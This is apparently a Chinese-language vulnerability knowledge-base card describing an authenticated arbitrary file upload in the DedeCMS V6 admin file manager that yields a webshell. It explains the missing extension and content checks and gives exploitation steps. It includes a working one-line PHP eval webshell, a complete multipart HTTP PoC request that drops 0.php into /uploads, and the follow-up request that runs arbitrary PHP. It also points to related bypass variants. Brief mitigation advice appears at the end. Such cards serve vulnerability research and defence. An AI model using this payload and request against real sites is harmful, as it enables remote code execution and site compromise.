---
id: web-generic-file-upload-dedecms-v6-file-manager-unfiltered-php
title: DedeCMS V6 后台文件管理器上传无扩展名/内容过滤：任意 .php 落盘直接得 WebShell
type: scenario
domain: web
path: web/generic/file-upload
technique: dedecms-v6-file-manager-unfiltered-upload-webshell
tags:
- php
- dedecms
- cms
- file-upload
- webshell
- backend
- unfiltered
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:14:03+08:00'
  notes: 已对照原文图01-03核对：fmdo=upload 直接 move_uploaded_file、无扩展名/内容过滤；按图03源码修正 PoC 需配套 upload<i>_name 文本字段。未验证点：原文未给原始 multipart 请求、无访问执行截图。
url: /docs/web/generic/file-upload/web-generic-file-upload-dedecms-v6-file-manager-unfiltered-php/
draft: false
kb_aliases:
- DedeCMS V6 文件上传 getshell
- file_manage_control.php fmdo=upload 任意文件上传
- DedeCMS 后台文件式管理器
- 0.php 图片马
---

## 一句话结论

DedeCMS V6 后台「附件管理 → 文件式管理器」的上传分支（`file_manage_control.php` 的 `fmdo=upload`）对上传文件不做扩展名、MIME 或内容任何检查，直接用客户端文件名 `move_uploaded_file` 到当前浏览目录（如 `/uploads`）；取得管理员会话后上传一个 `.php` 文件即可在 web 根下落地 WebShell，访问即执行。

## 原理

- 上传处理循环 `upload1` 到 `upload50` 的 50 个文件槽位：`$upfile` 取上传临时文件，`$upfile_name` 取同名配套文本字段（`upload<i>_name`）的值，判断 `is_uploaded_file($upfile)` 后直接 `move_uploaded_file($upfile, $cfg_basedir . $activepath . "/" . $upfile_name)`，成功后 `@unlink($upfile)`。
- 整段代码没有 `in_array` 扩展名白名单、没有 `preg_match` 黑名单、没有 `getimagesize`/内容检测，目标文件名完全来自请求里的 `upload<i>_name` 文本字段（客户端可任意填写），也不做随机化或改名；因此上传 `0.php` 并把 `upload1_name` 填成 `0.php`，文件就以 `0.php` 原样落到 `activepath` 目录。
- 目标目录 `activepath` 由后台文件管理器当前浏览目录决定（原文落在 `/uploads`），处于站点 web 根之下，PHP 文件被请求时由 Web 服务器正常解析执行，于是上传即 getshell。
- 原文演示的文件内容为 PNG 文件头后接 `<?=EVAL($_POST[1])?>`（图片马式内容）；因为服务端根本不检查内容与扩展名，文件直接以 `.php` 命名落盘后，PNG 头只是输出给浏览器的垃圾字符，后面的 PHP 标签照常执行。

## 触发条件

- 已取得 DedeCMS V6 后台管理员会话（上传接口位于后台）。
- 文件式管理器可访问、上传目录可写，且该目录在 web 根内、PHP 未被服务器禁止解析。
- 无需任何绕过技巧：不要求图片后缀、双写、`.htaccess` 或解析漏洞。

## 利用步骤

1. 登录后台，进入「附件管理 → 文件式管理器」，切换到 `/uploads` 等 web 可访问目录。
2. 点击「文件上传」，选择本地 `0.php`（内容如 `<?=eval($_POST[1]);?>`，或 PNG 头 + 一句话）。
3. 上传成功后在文件列表可见 `0.php`（原文截图即 `/uploads/0.php`）。
4. 访问 `http://target/uploads/0.php`，以 `1=phpinfo();` 等 POST 参数执行任意 PHP；也可直接访问确认执行。

## PoC

原文只给出界面操作截图与上传后的源码/执行情况，未给出原始 multipart 请求。按源码可构造：

```http
POST /dede/file_manage_control.php?fmdo=upload&activepath=/uploads HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>; ...

Content-Type: multipart/form-data; boundary=----x
------x
Content-Disposition: form-data; name="upload1"; filename="0.php"
Content-Type: application/octet-stream

<?=eval($_POST[1]);?>
------x
Content-Disposition: form-data; name="upload1_name"

0.php
------x--
```

（源码用 `$upfile_name = ${"upload".$i."_name"}` 从请求文本字段取目标文件名，故 multipart 需同时提交文件字段 `upload1` 和值等于目标文件名的文本字段 `upload1_name`；原文截图调试窗口中 `$upfile_name` 为 `0.jpg` 并被原样落盘。参数名/目录以页面表单为准。）

随后 `POST /uploads/0.php`，body `1=phpinfo();`。

## 变体与关联

- 同产品旧版本的文件管理器上传点曾有「危险函数内容检测」，需要用 `/*<?php ... ?>*/` 注释包裹绕过（见既有卡 `web-generic-file-upload-dedecms-content-check-comment-wrap-bypass`）；V6.0.3 该上传分支连内容检测都没有，属于同一入口的不同实现，利用更直接。
- 同后台的 `file_manage_control.php` 还有「文件编辑」分支（旧版本存在只删 `..`、黑名单扩展名的绕过，见 `web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include`）。
- 上传落地后可结合同 CMS 的模板包含/数据目录 PHP 执行扩大持久化。

## 检测与防御

- 上传接口使用扩展名白名单（仅图片/文档）并对文件名服务端重命名、随机化；`getimagesize` 校验图片。
- 上传目录移出 web 根，或对上传目录禁用 PHP 解析（Nginx `location ~ \.php$ { deny all; }`）。
- 后台文件管理器权限最小化，非必要关闭「文件式管理器」上传。

## 参考验证要点

- 原文图 01：后台文件式管理器 `/uploads` 列出目录，底部有「文件上传」按钮。
- 原文图 02：上传后的 `uploads/0.php` 内容为 PNG 头 + `<?=EVAL($_POST[1])?>`。
- 原文图 03：`file_manage_control.php` `fmdo=upload` 源码，`move_uploaded_file` 前无任何过滤。
